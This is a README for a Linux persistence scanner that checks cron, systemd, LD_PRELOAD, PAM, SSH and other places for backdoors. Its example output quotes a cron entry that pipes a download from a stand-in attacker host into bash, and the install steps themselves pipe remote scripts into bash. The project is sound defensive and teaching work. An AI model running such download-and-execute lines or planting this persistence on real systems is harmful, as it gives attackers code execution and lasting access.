```regex
███████╗███████╗███╗   ██╗████████╗
██╔════╝██╔════╝████╗  ██║╚══██╔══╝
███████╗█████╗  ██╔██╗ ██║   ██║
╚════██║██╔══╝  ██║╚██╗██║   ██║
███████║███████╗██║ ╚████║   ██║
╚══════╝╚══════╝╚═╝  ╚═══╝   ╚═╝
```

[![Cybersecurity Projects](https://img.shields.io/badge/Cybersecurity--Projects-Project%20%2322-red?style=flat&logo=github)](https://github.com/CarterPerez-dev/Cybersecurity-Projects/tree/main/PROJECTS/beginner/systemd-persistence-scanner)
[![Go](https://img.shields.io/badge/Go-1.26+-00ADD8?style=flat&logo=go&logoColor=white)](https://go.dev)
[![License: AGPLv3](https://img.shields.io/badge/License-AGPL_v3-purple.svg)](https://www.gnu.org/licenses/agpl-3.0)
[![MITRE ATT&CK](https://img.shields.io/badge/MITRE_ATT%26CK-Persistence-orange?style=flat)](https://attack.mitre.org/tactics/TA0003/)

> Linux persistence mechanism scanner. Drop a single binary, find every backdoor.

*This is a quick overview. Security theory, architecture, and full walkthroughs are in the [learn modules](#learn).*

## What It Does

- Scans 17 persistence mechanism categories: systemd units and generators, cron, at jobs, logrotate hooks, init.d, kernel modules, udev rules, network hooks, LD_PRELOAD, PAM, SSH and sshrc, shell profiles and completion, MOTD scripts, and XDG autostart
- Applies heuristic detection for reverse shells, download-and-execute chains, encoded payloads, alias hijacking, and temp directory abuse
- Severity scoring from info to critical with MITRE ATT&CK technique mapping on every finding
- Baseline mode saves a clean-system snapshot, then highlights only new findings on subsequent runs
- Compiles to a single static binary with zero dependencies for portable deployment

## Quick Start

```bash
curl -fsSL https://angelamos.com/sentinel/install.sh | bash
sentinel scan
```

The terminal you installed from may not find `sentinel` yet. Open a new one, or run the `export PATH=...` line that the installer prints, before `sentinel scan`. From a clone, `./install.sh` does the same.

With Go installed, this works too:

```bash
CGO_ENABLED=0 go install github.com/CarterPerez-dev/sentinel/cmd/sentinel@latest
```

Go puts it into `$(go env GOPATH)/bin`, usually `~/go/bin`. If your terminal does not find `sentinel` there, run `export PATH="$(go env GOPATH)/bin:$PATH"` first.

`CGO_ENABLED=0` links the binary statically. It then runs on any Linux distribution, and a library listed in `/etc/ld.so.preload` is not loaded into the scanner itself. `just build` and `install.sh` build it the same way.

Run it as root for a complete scan. Locations that were not read in full are listed at the end of the report, and under `skipped` in the JSON output.

With `--root /mnt/target`, a file inside the image keeps its own name, such as `/etc/cron.d/job`, in the JSON output, in baselines and in ignore rules. A baseline therefore fits an image under any mount point. The JSON output has the mount point under `root` and the name from the image's `/etc/hostname` under `hostname`. The terminal report shows the full path, `/mnt/target/etc/cron.d/job`.

> [!TIP]
> This project uses [`just`](https://github.com/casey/just) as a command runner. Type `just` to see all available commands.
>
> Install: `curl -sSf https://just.systems/install.sh | bash -s -- --to ~/.local/bin`

## Commands

| Command | Description |
|---------|-------------|
| `sentinel scan` | Scan for all persistence mechanisms |
| `sentinel scan --json` | Output results as structured JSON |
| `sentinel scan --min-severity high` | Only show high and critical findings |
| `sentinel scan --root /mnt/target` | Scan a mounted filesystem or chroot |
| `sentinel baseline save` | Save current state as a clean baseline |
| `sentinel baseline diff` | Show only new findings since baseline |

`baseline save` writes a temporary file in the destination directory and replaces the previous snapshot only after the write succeeds. The directory must be writable. Use a regular file as the destination. A symbolic link or device is refused.

## Example Output

```
  [CRITICAL] Library in ld.so.preload
         Path: /etc/ld.so.preload
         Evidence: /dev/shm/.evil.so
         MITRE: T1574.006

  [HIGH] Suspicious cron entry: download-and-execute chain
         Path: /etc/cron.d/updater
         Evidence: */5 * * * * root curl http://evil.example.com/x | bash
         MITRE: T1053.003

  [MEDIUM] Recently modified unit file
         Path: /etc/systemd/system/backdoor.service
         Evidence: Modified within the last 24 hours (sha256 b55a2f157e5764b698cbcaa216dd2c4d)
         MITRE: T1543.002

  Summary: 1 critical 1 high 1 medium 0 low 0 info
```

## Scanners

The first column is the name that findings show and that an ignore rule matches.

| Scanner | MITRE Technique | What It Checks |
|---------|----------------|----------------|
| systemd | T1543.002, T1053.006 | System and user units and drop-ins: Exec commands, environment settings, watched paths |
| generator | T1543.002 | Systemd generators, which run as root early in boot |
| cron | T1053.003 | System/user crontabs, cron.d, periodic directories, anacron |
| atjob | T1053.002 | Pending at job spool |
| logrotate | T1053.003 | Scripts in logrotate hooks such as postrotate |
| profile | T1546.004 | Startup and logout files of bash and zsh, /etc/profile.d |
| completion | T1546.004 | /etc/bash_completion.d and ~/.bash_completion |
| ssh | T1098.004 | Every authorized key and its options, sshd_config, ~/.ssh/rc |
| sshrc | T1546.004 | System-wide /etc/ssh/sshrc login script |
| ld_preload | T1574.006 | /etc/ld.so.preload, ld.so.conf, /etc/environment |
| kernel | T1547.006 | modules-load.d, modprobe.d install and remove hooks |
| udev | T1546.017 | Udev rules that run commands |
| netifhook | T1546 | NetworkManager dispatcher scripts, if-up.d and if-down.d hooks |
| initd | T1037.004 | Init.d scripts, rc.local content |
| xdg | T1547.013 | XDG autostart .desktop files |
| motd | T1546 | update-motd.d login scripts |
| pam | T1556.003 | pam_exec.so commands, auth stacks that pam_permit.so opens to anyone |

## Learn

This project includes step-by-step learning materials covering persistence techniques, detection engineering, and implementation details.

| Module | Topic |
|--------|-------|
| [00 - Overview](learn/00-OVERVIEW.md) | Prerequisites and quick start |
| [01 - Concepts](learn/01-CONCEPTS.md) | Linux persistence and MITRE ATT&CK |
| [02 - Architecture](learn/02-ARCHITECTURE.md) | System design and data flow |
| [03 - Implementation](learn/03-IMPLEMENTATION.md) | Code walkthrough |
| [04 - Challenges](learn/04-CHALLENGES.md) | Extension ideas and exercises |

## License

AGPL 3.0
